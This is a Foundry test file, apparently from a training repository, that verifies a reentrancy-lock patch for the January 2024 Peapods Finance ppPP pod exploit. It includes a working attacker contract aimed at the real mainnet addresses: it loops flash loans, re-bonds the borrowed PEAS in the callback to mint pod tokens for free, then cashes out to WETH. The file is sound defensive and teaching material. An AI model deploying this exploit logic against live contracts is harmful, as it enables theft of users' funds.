// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Peapods Finance ppPP pod (Jan 2024) flash() + bond() exploit.
//
// The fix (patch/fix.diff): a shared `lock` reentrancy modifier, as in Peapods' later
// DecentralizedIndex, guards flash(), bond() and debond(). A flash-loan callback can then
// no longer bond() the borrowed PEAS back in. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-01-PeapodsFinance_exp --match-path test/PeapodsFinance_patch.sol -vv

interface IERC20Like {
    function approve(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IUniswapV3RouterLike {
    struct ExactInputParams {
        bytes path;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
    }

    function exactInput(ExactInputParams memory params) external payable returns (uint256 amountOut);
}

interface IPod is IERC20Like {
    function flash(address _recipient, address _token, uint256 _amount, bytes memory _data) external;
    function bond(address _token, uint256 _amount) external;
    function debond(uint256 _amount, address[] memory, uint8[] memory) external;
    function DEBOND_FEE() external view returns (uint256);
}

IERC20Like constant DAI = IERC20Like(0x6B175474E89094C44Da98b954EedeAC495271d0F);
IPod constant POD = IPod(0xdbB20A979a92ccCcE15229e41c9B082D5b5d7E31);
IERC20Like constant WETH = IERC20Like(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IERC20Like constant PEAS = IERC20Like(0x02f92800F57BCD74066F5709F1Daa1A4302Df875);
IUniswapV3RouterLike constant ROUTER = IUniswapV3RouterLike(0xE592427A0AEce92De3Edee1F18E0157C05861564);

/// The DeFiHackLabs attack from test/PeapodsFinance_exp.sol (testExploit + callback +
/// PeasToWETH), moved into its own contract so it can run against both versions.
contract PeapodsAttacker {
    function run() external {
        uint8 i;
        while (i < 20) {
            DAI.approve(address(POD), 10e18);
            POD.flash(address(this), address(PEAS), PEAS.balanceOf(address(POD)), "");
            ++i;
        }

        address[] memory token = new address[](1);
        token[0] = address(PEAS);
        uint8[] memory percentage = new uint8[](1);
        percentage[0] = 100;
        POD.debond(POD.balanceOf(address(this)), token, percentage);

        PEAS.approve(address(ROUTER), type(uint256).max);
        bytes memory path = abi.encodePacked(address(PEAS), hex"002710", address(DAI), hex"0001f4", address(WETH));
        ROUTER.exactInput(
            IUniswapV3RouterLike.ExactInputParams({
                path: path,
                recipient: address(this),
                deadline: block.timestamp + 1000,
                amountIn: PEAS.balanceOf(address(this)),
                amountOutMinimum: 0
            })
        );
    }

    function callback(bytes calldata) external {
        PEAS.approve(address(POD), PEAS.balanceOf(address(this)));
        POD.bond(address(PEAS), PEAS.balanceOf(address(this)));
    }
}

/// An honest flash borrower: pays the fee and returns the loan with a plain transfer.
contract HonestBorrower {
    uint256 public seen;

    function borrow(uint256 amount) external {
        DAI.approve(address(POD), 10e18);
        POD.flash(address(this), address(PEAS), amount, "");
    }

    function callback(bytes calldata) external {
        seen = PEAS.balanceOf(address(this));
        PEAS.transfer(address(POD), seen);
    }
}

contract PeapodsFinancePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xdbb20a979a92cccce15229e41c9b082d5b5d7e31.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_109_653 - 1);
        vm.label(address(DAI), "DAI");
        vm.label(address(POD), "ppPP");
        vm.label(address(WETH), "WETH");
        vm.label(address(PEAS), "PEAS");
    }

    function _applyPatch() internal {
        vm.etch(address(POD), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (PeapodsAttacker attacker) {
        attacker = new PeapodsAttacker();
        deal(address(DAI), address(attacker), 200e18); // the PoC's 200 DAI of flash fees
    }

    /// Control: on the original code the attack mints ~12,876 ppPP for free and drains PEAS.
    function test_vulnerable_freeMintDrainsPod() public {
        uint256 podPeasBefore = PEAS.balanceOf(address(POD));
        uint256 supplyBefore = POD.totalSupply();
        PeapodsAttacker attacker = _newAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: pod PEAS before", podPeasBefore, 18);
        emit log_named_decimal_uint("vulnerable: pod PEAS after", PEAS.balanceOf(address(POD)), 18);
        emit log_named_decimal_uint("vulnerable: ppPP supply before", supplyBefore, 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        assertGt(WETH.balanceOf(address(attacker)), 0.12 ether, "attacker cashes out WETH");
        assertLt(PEAS.balanceOf(address(POD)), podPeasBefore - 25e18, "pod PEAS drained");
    }

    /// The patched contract: the same attack reverts with LOCKED; no ppPP minted, no PEAS lost.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 podPeasBefore = PEAS.balanceOf(address(POD));
        uint256 supplyBefore = POD.totalSupply();
        PeapodsAttacker attacker = _newAttacker();

        vm.expectRevert(bytes("LOCKED"));
        attacker.run();

        emit log_named_decimal_uint("patched: pod PEAS before", podPeasBefore, 18);
        emit log_named_decimal_uint("patched: pod PEAS after", PEAS.balanceOf(address(POD)), 18);
        emit log_named_decimal_uint("patched: ppPP supply after", POD.totalSupply(), 18);
        assertEq(PEAS.balanceOf(address(POD)), podPeasBefore, "pod keeps its PEAS");
        assertEq(POD.totalSupply(), supplyBefore, "no ppPP minted");
        assertEq(POD.balanceOf(address(attacker)), 0, "attacker holds no ppPP");
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gets no WETH");
        assertEq(DAI.balanceOf(address(attacker)), 200e18, "even the flash fees are rolled back");
    }

    /// The pod still works for honest users: bond, then debond, and the lock is released between calls.
    function test_patched_bondAndDebondStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(PEAS), alice, 20e18);
        uint256 podPeasBefore = PEAS.balanceOf(address(POD));

        vm.startPrank(alice);
        PEAS.approve(address(POD), 20e18);
        POD.bond(address(PEAS), 10e18);
        uint256 minted = POD.balanceOf(alice);
        emit log_named_decimal_uint("patched: ppPP for 10 PEAS (1% bond fee)", minted, 18);
        assertEq(minted, 9.9e18, "10 PEAS mint 10 ppPP minus the 1% bond fee");
        assertEq(PEAS.balanceOf(address(POD)), podPeasBefore + 10e18, "pod received the PEAS");

        POD.bond(address(PEAS), 10e18); // the lock was released after the first bond
        assertEq(POD.balanceOf(alice), 19.8e18);

        // debond() pays out a pro-rata share of the pod's PEAS after the debond fee.
        uint256 amount = POD.balanceOf(alice);
        uint256 afterFee = (amount * (10000 - POD.DEBOND_FEE())) / 10000;
        uint256 percX96 = (afterFee * 2 ** 96) / POD.totalSupply();
        uint256 expectedOut = (PEAS.balanceOf(address(POD)) * percX96) / 2 ** 96;
        address[] memory token = new address[](1);
        token[0] = address(PEAS);
        uint8[] memory percentage = new uint8[](1);
        percentage[0] = 100;
        POD.debond(amount, token, percentage);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: PEAS back from debond", PEAS.balanceOf(alice), 18);
        assertEq(POD.balanceOf(alice), 0, "all ppPP debonded");
        assertGt(expectedOut, 0);
        assertEq(PEAS.balanceOf(alice), expectedOut, "pro-rata PEAS paid out");
    }

    /// Plain flash loans still work: repay by transfer, the pod keeps its PEAS, the lock is released.
    function test_patched_flashLoanRepaidByTransferStillWorks() public {
        _applyPatch();
        HonestBorrower borrower = new HonestBorrower();
        deal(address(DAI), address(borrower), 10e18);
        uint256 podPeas = PEAS.balanceOf(address(POD));

        borrower.borrow(podPeas);

        assertEq(borrower.seen(), podPeas, "borrower received the whole loan");
        assertEq(PEAS.balanceOf(address(POD)), podPeas, "loan repaid");
        assertEq(DAI.balanceOf(address(borrower)), 0, "10 DAI fee paid");

        address bob = makeAddr("bob");
        deal(address(PEAS), bob, 1e18);
        vm.startPrank(bob);
        PEAS.approve(address(POD), 1e18);
        POD.bond(address(PEAS), 1e18); // lock released after flash()
        vm.stopPrank();
        assertEq(POD.balanceOf(bob), 0.99e18);
    }
}
